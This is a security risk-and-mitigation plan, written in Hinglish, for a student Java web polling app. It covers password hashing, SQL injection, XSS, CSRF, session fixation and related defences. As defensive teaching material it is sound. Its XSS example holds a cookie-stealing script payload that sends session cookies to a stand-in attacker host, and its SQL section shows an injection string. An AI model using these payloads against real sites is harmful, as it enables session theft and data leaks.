# Stage 1 — Major Security Risks & Proposed Solutions

Har risk ke saath: **(a) kya khatra hai → (b) hum kya karte hain → (c) kaunsi
PRD requirement cover hoti hai.**

---

## 1. Password attacks

| | |
|---|---|
| **Risk** | Agar passwords plain text store hon aur DB leak ho jaye, attacker sabke accounts le le. Common passwords ko dictionary attack se turant todha ja sakta hai. |
| **Solution** | **PBKDF2-With-HMAC-SHA256**, 120,000 iterations, **16-byte random salt** per user, 256-bit derived key. Salt same-password users ko bhi alag hash deta hai; slow iteration brute-force ko mehnga banati hai. |
| **PRD** | FR-01, NFR Security |

```java
// Concept — actual code Stage 5 me
SecretKeyFactory skf = SecretKeyFactory.getInstance("PBKDF2WithHmacSHA256");
byte[] key = skf.generateSecret(new PBEKeySpec(password.toCharArray(), salt, 120000, 256));
// DB me jaata hai: password_hash = hex(key),  salt = hex(random 16 bytes)
```

**Why not SHA-256 for passwords?** SHA-256 *fast* hai — GPU 10 billion hash/second
kar sakta hai. PBKDF2 *jaan boojh kar slow* hai, isliye brute-force viable nahi.

---

## 2. SQL Injection

| | |
|---|---|
| **Risk** | `String sql = "SELECT * FROM users WHERE email='" + email + "'"` — agar email me `x' OR '1'='1` aaya, poora table leak. |
| **Solution** | **`PreparedStatement` only**, everywhere, no exceptions. Query likhi jaati hai pehle, values baad me `?` se bind hoti hain — DB ko pata hi nahi chalta ki value aur query alag cheezein hain. |
| **PRD** | NFR Security |

```sql
-- Galat (vulnerable)
SELECT * FROM users WHERE email = 'x' OR '1'='1'

-- Sahi (PreparedStatement) — value kabhi query ka hissa nahi banti
SELECT * FROM users WHERE email = ?     -- bind: "x' OR '1'='1" → 0 rows
```

---

## 3. Cross-Site Scripting (XSS)

| | |
|---|---|
| **Risk** | Agar poll title me `<script>document.location='http://evil.com?c='+document.cookie</script>` likha jaaye, to har viewer ka session cookie chori ho sakta hai. |
| **Solution** | Har output ko **HTML-escape** karte hain (`Escaper.java` util): `< > & " '` → entities. Servlet me bhi `X-Content-Type-Options`, `X-Frame-Options`, `Referrer-Policy` headers. |
| **PRD** | NFR Security (Secure error handling) |

---

## 4. Cross-Site Request Forgery (CSRF)

| | |
|---|---|
| **Risk** | User logged-in hai; attacker ki website ek invisible form submit karti hai → user ke naam se vote ya poll delete ho jaata hai, bina uski marzi ke. |
| **Solution** | Har state-changing (POST) request ke saath **per-session CSRF token**. Servlet form me hidden field bhejta hai, server session ke token se compare karta hai. Match nahi hua → 403, action nahi hua. |
| **PRD** | NFR Security: "CSRF protection for state-changing requests" |

---

## 5. Session hijacking / fixation

| | |
|---|---|
| **Risk** | Attacker ka cookie chori karke ya pehle se known cookie ko login ke baad "fix" karke account access. |
| **Solution** | Login hone par **`session.invalidate()` + naya session** (session fixation rokne ke liye). Servlet container ka `HttpOnly` cookie flag (JS se cookie na mile). Idle timeout, explicit logout, aur `/admin/*` path par alag filter. |
| **PRD** | FR-02, FR-03 |

---

## 6. Privilege escalation (user → admin)

| | |
|---|---|
| **Risk** | Normal user seedha `/admin/dashboard` URL open kar le. |
| **Solution** | **Separate `AdminFilter`** jo har `/admin/*` request par session me `role=ADMIN` check karta hai. Admin accounts **public registration se nahi bante** — sirf DB seed script se. Har admin action `audit_logs` me record hota hai. |
| **PRD** | FR-03, Section 4B |

---

## 7. Duplicate / automated voting

| | |
|---|---|
| **Risk** | Ek user 100 baar vote kare → results manipulated. |
| **Solution** | **`UNIQUE(user_id, poll_id)` DB constraint** + Java-side pre-check + **transaction**. Java check alone race condition me fail ho sakta hai; DB constraint *authoritative* hai. Duplicate attempt ek **`suspicious_activities`** row bhi banata hai. |
| **PRD** | FR-06, FR-09 |

---

## 8. Data tampering (integrity)

| | |
|---|---|
| **Risk** | Koi DB file edit karke kisi ka vote badal de, ya result hijack kar le. |
| **Solution** | Har response ke saath **SHA-256 response_hash**. Admin "Verify Integrity" button se sab rows dobara hash karke compare karta hai. Mismatch → `integrity_ok = 0` + HIGH severity suspicious activity. |
| **PRD** | FR-07 |

### ⚠️ Humein yeh bhi saaf kehna hai (PRD FR-07 explicitly mandates this)
> SHA-256 **integrity check** hai, **encryption nahi**. Isse pata chalta hai data
> *bada ya nahi* — data *chhupa nahi jaata*. Aur kyunki hash **usi DB** me stored
> hai, agar attacker ko DB write access mil jaye to wo **naya hash bhi bana sakta
> hai**. Isliye hum:
> 1. Admin actions ki **audit trail** rakhte hain,
> 2. **Role-based access** lagate hain,
> 3. Documentation me limitation **accept** karte hain.
>
> Production-grade solution: hash ko **alag, write-protected system** me rakhna
> (hash chaining ya external notarization). College project ke liye yeh
> **honest, well-understood trade-off** hai.

---

## 9. Sensitive data in Git

| | |
|---|---|
| **Risk** | Password, API key, ya real polling data repo me chala jaaye — GitHub par permanently public. |
| **Solution** | `.gitignore` blocks `database/*.db`, `tools/`, `lib/*.jar`, `.env`. `README.md` me bhi sirf **demo credentials** (change karne wali). **Never** real user data. PRD Section 12 ka rule follow karte hain. |
| **PRD** | Section 12 |

---

## 10. Unhandled exceptions leaking internals

| | |
|---|---|
| **Risk** | Stack trace browser me dikhe → attacker ko package structure, SQL, file paths mil jaatein. |
| **Solution** | Har servlet me `try/catch` + generic friendly error page. Detailed error **sirf Tomcat log** me. Custom `error.jsp` / `error.html` for 404, 403, 500. |
| **PRD** | NFR Security: "Secure error handling" |

---

## 11. Brute-force login

| | |
|---|---|
| **Risk** | Attacker 10,000 password try kare. |
| **Solution** | **Repeated failed login detection** — 5 failed attempts (configurable) same IP/username par → `suspicious_activities` entry (HIGH). Admin dashboard par dikhata hai. (Full account lockout / CAPTCHA = future improvement.) |
| **PRD** | FR-09 |

---

## Risk → Feature mapping (quick revision)

```
Password leak          → PBKDF2 + salt              (Stage 5)
SQL injection          → PreparedStatement           (Stage 4 onwards)
XSS                    → Escaper util               (Stage 5 onwards)
CSRF                   → per-session token          (Stage 5 onwards)
Session fixation       → invalidate + recreate      (Stage 5)
Privilege escalation   → AdminFilter + no public    (Stage 6)
                       admin registration
Duplicate vote         → UNIQUE constraint + tx     (Stage 9)
Data tampering         → SHA-256 hash + verify      (Stage 10)
Missing accountability → audit_logs                 (Stage 11)
Anomaly blindness      → suspicious_activities      (Stage 12)
Secrets in Git         → .gitignore                 (Stage 2)
Info leak on error     → error pages + logging      (Stage 15)
Login brute force      → failed-attempt rule        (Stage 12)
```
